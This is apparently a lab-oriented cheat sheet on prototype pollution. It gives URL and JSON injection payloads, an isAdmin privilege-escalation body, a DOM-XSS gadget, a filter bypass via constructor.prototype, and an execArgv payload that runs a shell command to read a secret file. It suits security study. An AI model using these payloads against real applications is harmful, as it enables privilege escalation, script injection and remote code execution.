# Prototype Pollution

[← Back to index](../README.md) · Stage 2 (client-side) / Stage 3 (server-side)

Injecting a `__proto__` key pollutes every object, flipping a gadget property an app later trusts. **DOM Invader** automates the client-side hunt.

> **The one rule:** Pollution alone does nothing. You need the three-part chain: **source** (where you inject `__proto__`) → **gadget** (a property the app reads from the prototype) → **sink** (where that property becomes XSS, priv-esc, or RCE).

## Decision tree

```mermaid
flowchart TD
  A["Where is the merge?"] --> C["Client-side JS"]
  A --> S["Server-side (Node)"]
  C --> CP["Pollute via URL / JSON / form"]
  CP --> CG["DOM Invader finds gadget + sink"]
  CG --> CX["DOM XSS / privilege flag"]
  S --> SP["Pollute via JSON body __proto__"]
  SP --> SG{"Detectable gadget?"}
  SG -->|reflected prop| SR["Change behaviour / priv-esc"]
  SG -->|spawn/exec gadget| SRCE["RCE -> read file"]
```

## 1. Client-side

```text
# sources (where input is deep-merged)
?__proto__[gadget]=value
?__proto__.gadget=value
{"__proto__":{"gadget":"value"}}
# confirm (browser console, after ?__proto__[test]=polluted)
Object.prototype.test   // "polluted" = success
```

## 2. Server-side (Node)

```json
{"user":"me","__proto__":{"isAdmin":true}}
```
Can't see the prototype — confirm via a behaviour change: a reflected property, or `{"__proto__":{"json spaces":10}}` changing response whitespace, or a status flip.

## 3. Gadgets & sinks

```text
# client: a config read from the prototype flows into innerHTML / script src / eval -> DOM XSS
?__proto__[hitCallback]=alert(1)
# server RCE: pollute an option a child-process spawn reads
{"__proto__":{"execArgv":["--eval=require('child_process').execSync('cat /home/carlos/secret')"]}}
```

## Troubleshooting

- **Pollution not sticking** → try `constructor.prototype`; try dot vs bracket notation.
- **Polluted but no effect** → source without a gadget; enumerate properties the app reads (DOM Invader lists candidates).
- **Server: can't confirm** → use the `json spaces` / status-code technique.
- **Sanitised keys** → filters strip `__proto__` but miss `constructor.prototype` or nested forms.
